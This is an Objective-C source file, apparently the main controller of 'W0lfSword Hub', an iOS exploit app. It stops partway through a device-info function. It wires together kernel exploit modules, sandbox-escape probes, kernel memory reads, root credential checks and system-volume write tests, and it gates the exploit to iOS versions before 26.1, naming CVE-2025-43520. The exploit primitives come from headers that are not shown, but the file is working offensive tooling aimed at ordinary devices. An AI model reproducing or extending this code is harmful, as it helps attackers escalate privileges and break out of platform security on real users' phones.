// HubController.m — shared state/actions for the W0lfSword Hub app.
//
// L5.3 SSV bypass panel, L5.4 privilege escalation suite, L5.5 escalation
// report, L6.1 exploit runner, L6.2 kernel info, L6.3 log export, L6.4 crash
// scanning/export, L8.1 device matrix + super-verbose trace.

#import "HubController.h"

#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <sys/stat.h>
#import <sys/time.h>
#import <fcntl.h>
#import <errno.h>
#import <unistd.h>
#include <stdint.h>
#import <string.h>
#import <stdarg.h>
#import <time.h>
#import <dirent.h>

#import "kexploit/kexploit_opa334.h"
#import "kexploit/krw.h"
#import "kexploit/kutils.h"
#import "kexploit/offsets.h"
#import "kexploit/sandbox.h"
#import "kexploit/container_access.h"
#import "kexploit/bad_query_escape.h"
#import "kexploit/worse_query_escape.h"
#import "kexploit/mcm_bridge.h"
#import "kexploit/machine_info.h"
#import "sandbox_escape.h"
#import "utils/state.h"
#import "utils/tweak_log.h"
#import "hub_guard.h"
#import "hub_log.h"
#import "hub_suite.h"
#import "hub_panic.h"
#import "engine_stubs.h"
#import "TweakExploit.h"

extern uint64_t g_kernel_base;
extern uint64_t g_kernel_slide;

NSString *const HubControllerDidChangeNotification = @"HubControllerDidChangeNotification";

void HubLogStep(const char *step, const char *fmt, ...) {
    char msg[1800];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(msg, sizeof msg, fmt, ap);
    va_end(ap);
    TweakLog("[hub][%s] %s", step ? step : "APP", msg);
}

void HubLogErrno(const char *step, int err, const char *fmt, ...) {
    char msg[1600];
    va_list ap;
    va_start(ap, fmt);
    vsnprintf(msg, sizeof msg, fmt, ap);
    va_end(ap);
    TweakLog("[hub][%s] %s errno=%d (%s)", step ? step : "APP", msg, err, strerror(err));
}

NSString *HubISO8601Now(void) {
    time_t now = time(NULL);
    struct tm gmt;
    if (gmtime_r(&now, &gmt) == NULL) return @"1970-01-01T00:00:00Z";
    char buf[32];
    strftime(buf, sizeof buf, "%Y-%m-%dT%H:%M:%SZ", &gmt);
    return [NSString stringWithUTF8String:buf];
}

static NSString *HubStr(const char *s) {
    if (!s) return @"";
    NSString *str = [NSString stringWithUTF8String:s];
    return str ?: @"";
}

// ---------------------------------------------------------------------------
// small C helpers
// ---------------------------------------------------------------------------

static NSString *HubSysctlString(const char *name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    char *buf = (char *)malloc(size + 1);
    if (!buf) return nil;
    if (sysctlbyname(name, buf, &size, NULL, 0) != 0) {
        free(buf);
        return nil;
    }
    buf[size] = '\0';
    // trim trailing newline/NUL-ish whitespace
    size_t len = strlen(buf);
    while (len > 0 && (buf[len - 1] == '\n' || buf[len - 1] == '\r')) buf[--len] = '\0';
    NSString *s = [NSString stringWithUTF8String:buf];
    free(buf);
    return s;
}

static long long HubSysctlInt64(const char *name) {
    unsigned char buf[16];
    memset(buf, 0, sizeof buf);
    size_t size = sizeof buf;
    if (sysctlbyname(name, buf, &size, NULL, 0) != 0) return 0;
    if (size == 4) {
        int32_t v = 0;
        memcpy(&v, buf, sizeof v);
        return (long long)v;
    }
    if (size == 8) {
        int64_t v = 0;
        memcpy(&v, buf, sizeof v);
        return (long long)v;
    }
    return 0;
}

static const char *HubSoCName(uint32_t family) {
    switch (family) {
        case CPUFAMILY_ARM_TYPHOON: return "A8";
        case CPUFAMILY_ARM_TWISTER: return "A9";
        case CPUFAMILY_ARM_HURRICANE: return "A10";
        case CPUFAMILY_ARM_MONSOON_MISTRAL: return "A11";
        case CPUFAMILY_ARM_VORTEX_TEMPEST: return "A12";
        case CPUFAMILY_ARM_LIGHTNING_THUNDER: return "A13";
        case CPUFAMILY_ARM_FIRESTORM_ICESTORM: return "A14/M1";
        case CPUFAMILY_ARM_BLIZZARD_AVALANCHE: return "A15/M2";
        case CPUFAMILY_ARM_EVEREST_SAWTOOTH: return "A16";
        case CPUFAMILY_ARM_COLL: return "A17";
        case CPUFAMILY_ARM_IBIZA: return "M3";
        case CPUFAMILY_ARM_TUPAI: return "A18";
        case CPUFAMILY_ARM_TAHITI: return "A18 Pro";
        case CPUFAMILY_ARM_DONAN: return "M4";
        default: return "unknown";
    }
}

static int HubWriteFile(const char *path, const void *data, size_t len) {
    if (!path || !path[0] || (!data && len > 0)) {
        errno = EINVAL;
        return -1;
    }
    int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, 0600);
    if (fd < 0) return -1;
    const char *p = (const char *)data;
    size_t written = 0;
    while (written < len) {
        ssize_t n = write(fd, p + written, len - written);
        if (n < 0) {
            if (errno == EINTR) continue;
            int e = errno;
            close(fd);
            errno = e;
            return -1;
        }
        written += (size_t)n;
    }
    (void)fsync(fd);
    (void)fchmod(fd, 0600);
    if (close(fd) != 0) return -1;
    return 0;
}

// SSV-protected write test: raw POSIX create+write+unlink.
// Returns 0 = succeeded, 1 = blocked (denied/read-only/missing), 2 = failure.
static int HubSSVWriteProbe(const char *path, int *out_err, char *detail, size_t detail_sz) {
    if (out_err) *out_err = 0;
    if (detail && detail_sz) detail[0] = '\0';
    if (!path || !path[0]) {
        if (out_err) *out_err = EINVAL;
        if (detail && detail_sz) snprintf(detail, detail_sz, "no probe path");
        return 2;
    }
    errno = 0;
    int fd = open(path, O_CREAT | O_EXCL | O_WRONLY, 0600);
    if (fd < 0) {
        int e = errno;
        if (out_err) *out_err = e;
        int blocked = (e == EPERM || e == EACCES || e == EROFS || e == ENOENT || e == ENOTDIR);
        if (detail && detail_sz) {
            snprintf(detail, detail_sz, "%s: %s (%d)",
                     blocked ? "blocked as expected" : "unexpected open error",
                     strerror(e), e);
        }
        return blocked ? 1 : 2;
    }
    static const char kPayload[] = "w0lfsword-hub-ssv-probe\n";
    size_t payload_len = sizeof(kPayload) - 1;
    errno = 0;
    ssize_t wr = write(fd, kPayload, payload_len);
    int wr_err = errno;
    close(fd);
    if (wr != (ssize_t)payload_len) {
        int e = (wr < 0) ? wr_err : EIO;
        unlink(path);
        if (out_err) *out_err = e;
        if (detail && detail_sz) snprintf(detail, detail_sz, "write failed: %s (%d)", strerror(e), e);
        return 2;
    }
    errno = 0;
    int ur = unlink(path);
    int ue = errno;
    if (ur != 0) {
        if (out_err) *out_err = ue;
        if (detail && detail_sz) snprintf(detail, detail_sz, "write ok but delete failed: %s (%d)", strerror(ue), ue);
        return 2;
    }
    if (out_err) *out_err = 0;
    if (detail && detail_sz) snprintf(detail, detail_sz, "write+delete ok (%zu B)", payload_len);
    return 0;
}

// ---------------------------------------------------------------------------
// probe suite callbacks (hub_suite.c worker runner)
// ---------------------------------------------------------------------------

typedef struct {
    char var_tmp[256];
    char documents[512];
    char ssv_probe[256];
    char perm_path[256];
    char ios_version[32];
    int safe_mode;
    int guard_disabled;
    int exploit_done;
} HubProbeCtx;

static void HubProbeSet(hub_probe_result_t *out, hub_probe_status_t status,
                        int err_no, const char *detail) {
    out->status = status;
    out->err_no = err_no;
    if (detail) {
        strncpy(out->detail, detail, sizeof(out->detail) - 1);
        out->detail[sizeof(out->detail) - 1] = '\0';
    } else {
        out->detail[0] = '\0';
    }
}

static void HubProbeLog(const char *id, const char *phase, const hub_probe_result_t *r) {
    TweakLog("[hub][PROBE] %s %s status=%s errno=%d elapsed=%ums detail=%s",
             id ? id : "?",
             phase ? phase : "?",
             hub_probe_status_name(r->status),
             r->err_no,
             r->elapsed_ms,
             r->detail);
}

static void HubProbeDirRW(const char *dir, hub_probe_result_t *out) {
    if (!dir || !dir[0]) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (directory unavailable)");
        return;
    }
    static unsigned long probeSeq = 0;
    unsigned long seq = __atomic_add_fetch(&probeSeq, 1, __ATOMIC_RELAXED);
    char path[768];
    int n = snprintf(path, sizeof path, "%s/.w0lf_hub_probe_%ld_%llu_%lu",
                     dir, (long)getpid(), (unsigned long long)(uint64_t)time(NULL), seq);
    if (n < 0 || (size_t)n >= sizeof path) {
        HubProbeSet(out, HUB_PROBE_FAIL, ENAMETOOLONG, "probe path too long");
        return;
    }
    static const char kPayload[] = "w0lfsword-hub-probe\n";
    size_t payload_len = sizeof(kPayload) - 1;
    errno = 0;
    int fd = open(path, O_CREAT | O_EXCL | O_RDWR, 0600);
    if (fd < 0) {
        int e = errno;
        int blocked = (e == EPERM || e == EACCES || e == EROFS);
        char detail[192];
        snprintf(detail, sizeof detail, "create failed: %s (%d)", strerror(e), e);
        HubProbeSet(out, blocked ? HUB_PROBE_DENIED : HUB_PROBE_FAIL, e, detail);
        return;
    }
    ssize_t wr = write(fd, kPayload, payload_len);
    int wr_err = errno;
    if (wr != (ssize_t)payload_len) {
        int e = (wr < 0) ? wr_err : EIO;
        close(fd);
        unlink(path);
        char detail[192];
        snprintf(detail, sizeof detail, "write failed: %s (%d)", strerror(e), e);
        HubProbeSet(out, (e == EPERM || e == EACCES || e == EROFS) ? HUB_PROBE_DENIED : HUB_PROBE_FAIL, e, detail);
        return;
    }
    lseek(fd, 0, SEEK_SET);
    char readback[64];
    memset(readback, 0, sizeof readback);
    ssize_t rd = read(fd, readback, payload_len);
    int rd_err = errno;
    close(fd);
    errno = 0;
    int del_rc = unlink(path);
    int del_err = errno;
    if (rd != (ssize_t)payload_len || memcmp(readback, kPayload, payload_len) != 0) {
        int e = (rd < 0) ? rd_err : EIO;
        char detail[192];
        snprintf(detail, sizeof detail, "read-back mismatch: %s (%d)", strerror(e), e);
        HubProbeSet(out, HUB_PROBE_FAIL, e, detail);
        return;
    }
    if (del_rc != 0) {
        char detail[192];
        snprintf(detail, sizeof detail, "delete failed: %s (%d)", strerror(del_err), del_err);
        HubProbeSet(out, (del_err == EPERM || del_err == EACCES || del_err == EROFS) ? HUB_PROBE_DENIED : HUB_PROBE_FAIL,
                    del_err, detail);
        return;
    }
    char detail[192];
    snprintf(detail, sizeof detail, "write+read+delete ok (%zu B)", payload_len);
    HubProbeSet(out, HUB_PROBE_PASS, 0, detail);
}

static void HubProbeVarTmp(void *ctx, hub_probe_result_t *out) {
    HubProbeCtx *c = (HubProbeCtx *)ctx;
    TweakLog("[hub][PROBE] start var_tmp_rw target=%s", c->var_tmp);
    HubProbeDirRW(c->var_tmp, out);
    HubProbeLog("var_tmp_rw", "end", out);
}

static void HubProbeDocuments(void *ctx, hub_probe_result_t *out) {
    HubProbeCtx *c = (HubProbeCtx *)ctx;
    TweakLog("[hub][PROBE] start documents_rw target=%s", c->documents);
    HubProbeDirRW(c->documents, out);
    HubProbeLog("documents_rw", "end", out);
}

static void HubProbePermRead(void *ctx, hub_probe_result_t *out) {
    HubProbeCtx *c = (HubProbeCtx *)ctx;
    TweakLog("[hub][PROBE] start perm_read target=%s", c->perm_path);
    errno = 0;
    int fd = open(c->perm_path, O_RDONLY);
    if (fd < 0) {
        int e = errno;
        int blocked = (e == EPERM || e == EACCES || e == EROFS || e == ENOENT);
        char detail[192];
        snprintf(detail, sizeof detail, "%s: %s (%d)",
                 blocked ? "read blocked" : "open failed", strerror(e), e);
        HubProbeSet(out, blocked ? HUB_PROBE_DENIED : HUB_PROBE_FAIL, e, detail);
        HubProbeLog("perm_read", "end", out);
        return;
    }
    char scratch[32];
    ssize_t rd = read(fd, scratch, sizeof scratch);
    int rd_err = errno;
    close(fd);
    memset(scratch, 0, sizeof scratch);
    if (rd < 0) {
        char detail[192];
        snprintf(detail, sizeof detail, "read failed: %s (%d)", strerror(rd_err), rd_err);
        HubProbeSet(out, (rd_err == EPERM || rd_err == EACCES) ? HUB_PROBE_DENIED : HUB_PROBE_FAIL,
                    rd_err, detail);
    } else {
        char detail[192];
        snprintf(detail, sizeof detail, "readable (%zd B sampled)", rd);
        HubProbeSet(out, HUB_PROBE_PASS, 0, detail);
    }
    HubProbeLog("perm_read", "end", out);
}

static void HubProbeSandboxStatus(void *ctx, hub_probe_result_t *out) {
    (void)ctx;
    TweakLog("[hub][PROBE] start sandbox_escape_status");
    int rc = check_sandbox_var_rw();
    char detail[192];
    if (rc == 0) {
        snprintf(detail, sizeof detail, "check_sandbox_var_rw=0 (sandbox rw /private/var)");
        HubProbeSet(out, HUB_PROBE_PASS, 0, detail);
    } else {
        snprintf(detail, sizeof detail, "check_sandbox_var_rw=%d (sandboxed / not escaped)", rc);
        HubProbeSet(out, HUB_PROBE_DENIED, EPERM, detail);
    }
    HubProbeLog("sandbox_escape_status", "end", out);
}

static void HubProbeMCM(void *ctx, hub_probe_result_t *out) {
    (void)ctx;
    TweakLog("[hub][PROBE] start mcm_container_probe");
    if (!mcm_bridge_available()) {
        HubProbeSet(out, HUB_PROBE_DENIED, ENOSYS,
                    "MCM bridge unavailable (libsystem_containermanager not loaded)");
        HubProbeLog("mcm_container_probe", "end", out);
        return;
    }
    bool ok = userspace_container_probe();
    HubProbeSet(out, ok ? HUB_PROBE_PASS : HUB_PROBE_DENIED, ok ? 0 : EPERM,
                ok ? "container access active (userspace lease/enumeration)"
                   : "container access denied (MCM bridge loaded; identity not trusted)");
    HubProbeLog("mcm_container_probe", "end", out);
}

static void HubProbeBadQuery(void *ctx, hub_probe_result_t *out) {
    (void)ctx;
    TweakLog("[hub][PROBE] start bad_query_probe");
    if (!mcm_bridge_available()) {
        HubProbeSet(out, HUB_PROBE_DENIED, ENOSYS, "MCM bridge unavailable");
        HubProbeLog("bad_query_probe", "end", out);
        return;
    }
    bool ok = bad_query_probe();
    HubProbeSet(out, ok ? HUB_PROBE_PASS : HUB_PROBE_DENIED, ok ? 0 : EPERM,
                ok ? "bad_query traversal read escape active"
                   : "bad_query traversal denied (no path opened)");
    HubProbeLog("bad_query_probe", "end", out);
}

static void HubProbeWorseQuery(void *ctx, hub_probe_result_t *out) {
    (void)ctx;
    TweakLog("[hub][PROBE] start worse_query_probe group=%s", WORSE_QUERY_DEFAULT_GROUP);
    if (!worse_query_group_available(WORSE_QUERY_DEFAULT_GROUP)) {
        char detail[192];
        snprintf(detail, sizeof detail, "skipped (App Group entitlement not granted: %s)",
                 WORSE_QUERY_DEFAULT_GROUP);
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, detail);
        HubProbeLog("worse_query_probe", "end", out);
        return;
    }
    bool ok = worse_query_probe(WORSE_QUERY_DEFAULT_GROUP);
    HubProbeSet(out, ok ? HUB_PROBE_PASS : HUB_PROBE_DENIED, ok ? 0 : EPERM,
                ok ? "worse_query ESCAPE ACTIVE (App Group path opened)"
                   : "worse_query denied (no path opened)");
    HubProbeLog("worse_query_probe", "end", out);
}

static void HubProbeKernelRW(void *ctx, hub_probe_result_t *out) {
    HubProbeCtx *c = (HubProbeCtx *)ctx;
    TweakLog("[hub][PROBE] start kernel_rw_smoke");
    if (c->safe_mode) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (safe mode)");
    } else if (c->guard_disabled) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (panic guard)");
    } else if (!c->exploit_done || !exploit_is_done()) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (exploit not done - sandbox not escaped)");
    } else {
        uint64_t self_proc = proc_self();
        if (!self_proc) {
            HubProbeSet(out, HUB_PROBE_FAIL, EFAULT, "smoke failed (proc_self NULL)");
        } else {
            uint64_t pid = kread64(self_proc + off_proc_p_pid);
            if (pid == (uint64_t)getpid()) {
                HubProbeSet(out, HUB_PROBE_PASS, 0, "live (kread64 pid match)");
            } else {
                char detail[192];
                snprintf(detail, sizeof detail, "smoke mismatch (read pid=%llu expected=%d)",
                         (unsigned long long)pid, getpid());
                HubProbeSet(out, HUB_PROBE_FAIL, EIO, detail);
            }
        }
    }
    HubProbeLog("kernel_rw_smoke", "end", out);
}

static void HubProbeUcred(void *ctx, hub_probe_result_t *out) {
    HubProbeCtx *c = (HubProbeCtx *)ctx;
    TweakLog("[hub][PROBE] start ucred_readback");
    if (c->safe_mode) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (safe mode)");
    } else if (c->guard_disabled) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (panic guard)");
    } else if (!c->exploit_done || !exploit_is_done()) {
        HubProbeSet(out, HUB_PROBE_SKIPPED, 0, "skipped (exploit not done - sandbox not escaped)");
    } else {
        uint64_t self_proc = proc_self();
        if (!self_proc) {
            HubProbeSet(out, HUB_PROBE_FAIL, EFAULT, "read-back failed (proc_self NULL)");
        } else {
            uint32_t uid = 0, gid = 0, groups0 = 0;
            int rc = sandbox_escape_read_posix_creds(self_proc, &uid, &gid, &groups0);
            if (rc != 0) {
                char detail[192];
                snprintf(detail, sizeof detail, "read-back failed (rc=%d)", rc);
                HubProbeSet(out, HUB_PROBE_FAIL, EIO, detail);
            } else if (uid == 0 && gid == 0 && groups0 == 0) {
                HubProbeSet(out, HUB_PROBE_PASS, 0, "root:wheel active (uid=0 gid=0 groups[0]=0)");
            } else {
                char detail[192];
                snprintf(detail, sizeof detail, "user creds (uid=%u gid=%u groups[0]=%u)",
                         uid, gid, groups0);
                HubProbeSet(out, HUB_PROBE_PASS, 0, detail);
            }
        }
    }
    HubProbeLog("ucred_readback", "end", out);
}

static void HubProbeSSVWrite(void *ctx, hub_probe_result_t *out) {
    HubProbeCtx *c = (HubProbeCtx *)ctx;
    TweakLog("[hub][PROBE] start ssv_system_write target=%s", c->ssv_probe);
    int err = 0;
    char detail[192];
    int rc = HubSSVWriteProbe(c->ssv_probe, &err, detail, sizeof detail);
    if (rc == 0) HubProbeSet(out, HUB_PROBE_PASS, 0, detail);
    else if (rc == 1) HubProbeSet(out, HUB_PROBE_DENIED, err, detail);
    else HubProbeSet(out, HUB_PROBE_FAIL, err, detail);
    HubProbeLog("ssv_system_write", "end", out);
}

static void HubProbeProgress(size_t index, size_t total,
                             const hub_probe_result_t *r, void *user_ctx) {
    (void)user_ctx;
    TweakLog("[hub][PROBE] [%zu/%zu] %-7s %-24s errno=%d %ums %s",
             index + 1, total, hub_probe_status_name(r->status), r->id,
             r->err_no, r->elapsed_ms, r->detail);
}

// ---------------------------------------------------------------------------
// engine observer
// ---------------------------------------------------------------------------

static void HubEngineObserver(int status, int attempt, int cycle) {
    (void)status; (void)attempt; (void)cycle;
    dispatch_async(dispatch_get_main_queue(), ^{
        HubController *c = [HubController shared];
        [c refreshRunnerDynamic];
        [[NSNotificationCenter defaultCenter] postNotificationName:HubControllerDidChangeNotification object:c];
    });
}

@interface HubController ()
@property (nonatomic, copy) NSString *documentsDir;
@property (nonatomic, copy) NSString *appSupportDir;
@property (nonatomic, copy) NSString *documentsLogPath;
@property (nonatomic, copy) NSString *appSupportLogPath;
@property (nonatomic, copy) NSString *reportPath;
@property (nonatomic, copy) NSString *crashDir;
@property (nonatomic, copy) NSString *crashReportPath;
@property (nonatomic, copy) NSString *launchISO;
@property (nonatomic, copy) NSString *buildType;
@property (nonatomic, copy) NSString *deviceInfoText;
@property (nonatomic, copy) NSString *testMatrixText;
@property (nonatomic, copy) NSString *kernelInfoText;
@property (nonatomic, copy) NSString *compatibilityText;
@property (nonatomic, copy) NSString *escalationSummaryText;
@property (nonatomic, copy) NSString *ssvText;
@property (nonatomic, copy) NSString *probeSummaryText;
@property (nonatomic, copy) NSArray *probeRows;
@property (nonatomic, copy) NSString *panicSummaryText;
@property (nonatomic, copy) NSArray *panicRows;
@property (nonatomic, copy) NSString *runnerStatusText;
@property (nonatomic, copy) NSString *runnerDetailText;
@property (nonatomic, copy) NSString *lastRunnerMessage;
@property (nonatomic, copy) NSString *scannedCrashDirsText;
@property (atomic, assign) BOOL running;
@property (atomic, assign) BOOL stopRequested;
@property (nonatomic, assign) BOOL exploitDone;
@property (nonatomic, assign) BOOL guardDisabled;
@property (nonatomic, assign) BOOL ssvActive;
@property (nonatomic, copy) NSDictionary *deviceInfo;
@property (nonatomic, copy) NSDictionary *offsetsInfo;
@property (nonatomic, copy) NSDictionary *kernelInfo;
@property (nonatomic, copy) NSDictionary *ssvState;
@property (nonatomic, copy) NSDictionary *runnerState;
@property (nonatomic, copy) NSDictionary *compatibility;
@property (nonatomic, copy) NSDictionary *escalation;
@property (nonatomic, copy) NSString *lastProbeISO;
@property (nonatomic, assign) BOOL bootstrapped;
@property (nonatomic, assign) BOOL exportingLogs;
@property (atomic, assign) BOOL suiteRunning;
@property (nonatomic, assign) unsigned long lastExportedTotal;
@property (nonatomic, retain) NSTimer *exportTimer;

- (void)postChange;
- (void)periodicTick:(NSTimer *)timer;
- (NSDictionary *)loadOffsetsInfo;
- (void)runProbeSuiteInternalWithReason:(NSString *)reason;
- (void)runSsvPanelInternal;
- (void)scanPanicsInternalWithReason:(NSString *)reason;
- (NSArray *)crashDirectories;
- (BOOL)exportLogsInternal:(BOOL)explicitExport;
- (void)exportReportInternalWithReason:(NSString *)reason;
@end

@implementation HubController {
    hub_panic_list_t *_panicList;
    hub_suite_report_t _lastSuiteReport;
    BOOL _hasSuiteReport;
}

+ (instancetype)shared {
    static HubController *shared = nil;
    @synchronized(self) {
        if (!shared) shared = [[HubController alloc] init];
    }
    return shared;
}

- (void)postChange {
    if ([NSThread isMainThread]) {
        [[NSNotificationCenter defaultCenter] postNotificationName:HubControllerDidChangeNotification
                                                            object:self];
    } else {
        dispatch_async(dispatch_get_main_queue(), ^{
            [[NSNotificationCenter defaultCenter] postNotificationName:HubControllerDidChangeNotification
                                                                object:self];
        });
    }
}

// ---------------------------------------------------------------------------
// bootstrap
// ---------------------------------------------------------------------------

- (void)bootstrap {
    if (self.bootstrapped) return;
    self.bootstrapped = YES;

    NSArray *docsPaths = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    NSArray *supportPaths = NSSearchPathForDirectoriesInDomains(NSApplicationSupportDirectory,
                                                                NSUserDomainMask, YES);
    self.documentsDir = docsPaths.count ? [docsPaths firstObject] : [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    self.appSupportDir = supportPaths.count ? [supportPaths firstObject] : [NSHomeDirectory() stringByAppendingPathComponent:@"Library/Application Support"];

    NSFileManager *fm = [NSFileManager defaultManager];
    NSError *dirErr = nil;
    [fm createDirectoryAtPath:self.documentsDir withIntermediateDirectories:YES attributes:nil error:&dirErr];
    [fm createDirectoryAtPath:self.appSupportDir withIntermediateDirectories:YES attributes:nil error:&dirErr];
    self.crashDir = [self.documentsDir stringByAppendingPathComponent:@"crash"];
    [fm createDirectoryAtPath:self.crashDir withIntermediateDirectories:YES attributes:nil error:&dirErr];

    self.documentsLogPath = [self.documentsDir stringByAppendingPathComponent:@"hub.log"];
    self.appSupportLogPath = [self.appSupportDir stringByAppendingPathComponent:@"hub.log"];
    self.reportPath = [self.documentsDir stringByAppendingPathComponent:@"hub-report.json"];
    self.crashReportPath = [self.documentsDir stringByAppendingPathComponent:@"hub-crash-report.json"];
    self.launchISO = HubISO8601Now();

#ifdef DEBUG
    self.buildType = @"debug (KPRINTF enabled)";
#else
    self.buildType = @"release (KPRINTF compiled out)";
#endif

    hub_log_reset();
    tweak_log_set_hook(hub_log_hook_sink);
    hub_guard_init([self.appSupportDir UTF8String]);
    hub_guard_state_t guardState = hub_guard_register_launch();
    self.guardDisabled = (guardState == HUB_GUARD_DISABLED) || hub_guard_is_disabled();
    self.exploitDone = exploit_is_done() ? YES : NO;
    self.lastRunnerMessage = @"idle (auto-run OFF)";

    hub_exploit_set_observer(HubEngineObserver);
    hub_exploit_reset_state();

    HubLogStep("BOOT", "W0lfSword Hub shell starting (pid=%d uid=%d gid=%d)", getpid(), getuid(), getgid());
    HubLogStep("BOOT", "launch env: bundle=%s version=%s build=%s build_type=%s",
               [[[NSBundle mainBundle] bundleIdentifier] UTF8String] ?: "(nil)",
               [[[[NSBundle mainBundle] infoDictionary] objectForKey:@"CFBundleShortVersionString"] UTF8String] ?: "(nil)",
               [[[[NSBundle mainBundle] infoDictionary] objectForKey:@"CFBundleVersion"] UTF8String] ?: "(nil)",
               [self.buildType UTF8String]);
    HubLogStep("BOOT", "launch env: home=%s docs=%s appSupport=%s tmp=%s",
               [NSHomeDirectory() UTF8String] ?: "(nil)",
               [self.documentsDir UTF8String] ?: "(nil)",
               [self.appSupportDir UTF8String] ?: "(nil)",
               [NSTemporaryDirectory() UTF8String] ?: "(nil)");
    HubLogStep("BOOT", "launch env: locale=%s timezone=%s built=%s %s",
               [[[NSLocale currentLocale] localeIdentifier] UTF8String] ?: "(nil)",
               [[[NSTimeZone localTimeZone] name] UTF8String] ?: "(nil)",
               __DATE__, __TIME__);
    HubLogStep("BOOT", "log paths: docs=%s appSupport=%s report=%s crashReport=%s",
               [self.documentsLogPath UTF8String] ?: "(nil)",
               [self.appSupportLogPath UTF8String] ?: "(nil)",
               [self.reportPath UTF8String] ?: "(nil)",
               [self.crashReportPath UTF8String] ?: "(nil)");
    HubLogStep("BOOT", "panic guard: disabled=%d crash_count=%d safe_mode=%d kernel_allowed=%d",
               self.guardDisabled ? 1 : 0, hub_guard_crash_count(),
               hub_guard_is_safe_mode() ? 1 : 0, hub_guard_kernel_allowed() ? 1 : 0);
    HubLogStep("BOOT", "auto-run policy: exploit runner OFF (needs in-app confirmation); safe userspace probes run once at launch");

    [self refreshDeviceInfo];
    [self refreshKernelInfo];
    [self refreshEscalationSummary];
    [self refreshRunnerDynamic];

    self.exportTimer = [NSTimer scheduledTimerWithTimeInterval:2.0
                                                        target:self
                                                      selector:@selector(periodicTick:)
                                                      userInfo:nil
                                                       repeats:YES];
    [self exportLogsInternal:NO];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        [self runProbeSuiteInternalWithReason:@"auto-launch"];
        [self scanPanicsInternalWithReason:@"auto-launch"];
        dispatch_async(dispatch_get_main_queue(), ^{
            [self exportReportInternalWithReason:@"auto-launch"];
            [self exportLogsInternal:NO];
        });
    });
}

- (void)periodicTick:(NSTimer *)timer {
    (void)timer;
    if (!self.exportingLogs && hub_log_view_total() != self.lastExportedTotal) {
        [self exportLogsInternal:NO];
    }
}

// ---------------------------------------------------------------------------
// device info / compatibility (L8.1)
// ---------------------------------------------------------------------------

- (NSDictionary *)loadOffsetsInfo {
    NSString *path = [[NSBundle mainBundle] pathForResource:@"offsets" ofType:@"json"];
    NSOperatingSystemVersion osv = [[NSProcessInfo processInfo] operatingSystemVersion];
    double running = osv.majorVersion + osv.minorVersion / 100.0 + osv.patchVersion / 10000.0;
    BOOL gateOpen = (running + 0.0001 >= 17.0) && (running + 0.0001 < 26.1);
    if (!path) {
        return @{ @"error": @"offsets.json missing", @"gate_open": @(gateOpen),
                  @"threshold": @"missing", @"count": @0, @"itk_space": @0,
                  @"summary": @"offsets.json missing" };
    }
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data) {
        return @{ @"error": @"offsets.json unreadable", @"gate_open": @(gateOpen),
                  @"threshold": @"unreadable", @"count": @0, @"itk_space": @0,
                  @"summary": @"offsets.json unreadable" };
    }
    NSError *err = nil;
    NSDictionary *root = [NSJSONSerialization JSONObjectWithData:data options:0 error:&err];
    NSArray *versions = [root isKindOfClass:[NSDictionary class]] ? root[@"versions"] : nil;
    if (![versions isKindOfClass:[NSArray class]]) {
        return @{ @"error": @"offsets.json parse error", @"gate_open": @(gateOpen),
                  @"threshold": @"parse-error", @"count": @0, @"itk_space": @0,
                  @"summary": @"offsets.json parse error" };
    }
    NSDictionary *chosen = nil;
    for (NSDictionary *entry in versions) {
        if (![entry isKindOfClass:[NSDictionary class]]) continue;
        NSArray *parts = [entry[@"threshold"] componentsSeparatedByString:@"."];
        if (parts.count < 2) continue;
        double t = [parts[0] doubleValue] + [parts[1] doubleValue] / 100.0;
        if (t <= running + 0.0001) chosen = entry;
    }
    if (!chosen) {
        NSString *summary = [NSString stringWithFormat:@"unsupported iOS %.2f (no offsets threshold <= running)", running];
        return @{ @"error": summary, @"gate_open": @(gateOpen),
                  @"threshold": @"none", @"count": @0, @"itk_space": @0,
                  @"summary": summary };
    }
    NSDictionary *offs = chosen[@"offsets"];
    NSNumber *itk = [offs isKindOfClass:[NSDictionary class]] ? offs[@"off_task_itk_space"] : nil;
    NSUInteger count = [offs isKindOfClass:[NSDictionary class]] ? offs.count : 0;
    NSString *threshold = chosen[@"threshold"] ?: @"?";
    NSString *gateText = gateOpen ? @"OPEN (engine accepts 17.0..<26.1)" : @"CLOSED (engine accepts 17.0..<26.1; DarkSword CVE-2025-43520 patched at 26.1+)";
    NSString *summary = [NSString stringWithFormat:@"%@ -> %lu offsets, itk_space=0x%lX; engine gate %@",
                         threshold, (unsigned long)count,
                         (unsigned long)[itk unsignedLongValue], gateText];
    return @{ @"threshold": threshold, @"count": @(count),
              @"itk_space": @([itk unsignedLongValue]),
              @"gate_open": @(gateOpen), @"summary": summary,
              @"running_ios": [NSString stringWithFormat:@"%.2f", running] };
}

- (void)refreshDeviceInfo {
    struct utsname uts;
    memset(&uts, 0, sizeof uts);
    uname(&uts);

    NSString *hwMachine = HubSysctlString("hw.machine");
    NSString *hwModel = HubSysctlString("hw.model");
    NSString *iosBuild = HubSysctlString("kern.osversion");
    NSString *kernVersion = HubSysctlString("kern.version");
    long long cpuFamily = HubSysctlInt64("hw.cpufamily");
    long long ncpu = HubSysctlInt64("hw.ncpu");
    long long memsize = HubSysctlInt64("hw.memsize");

    NSOperatingSystemVersion osv = [[NSProcessInfo processInfo] operatingSystemVersion];
    NSString *iosVersion = [NSString stringWithFormat:@"%ld.%ld.%ld",
                            (long)osv.majorVersion, (long)osv.minorVersion, (long)osv.patchVersion];
    NSString *systemVersion = [[UIDevice currentDevice] systemVersion] ?: iosVersion;
    NSString *productType = hwMachine.length ? hwMachine : [NSString stringWithUTF8String:uts.machine];
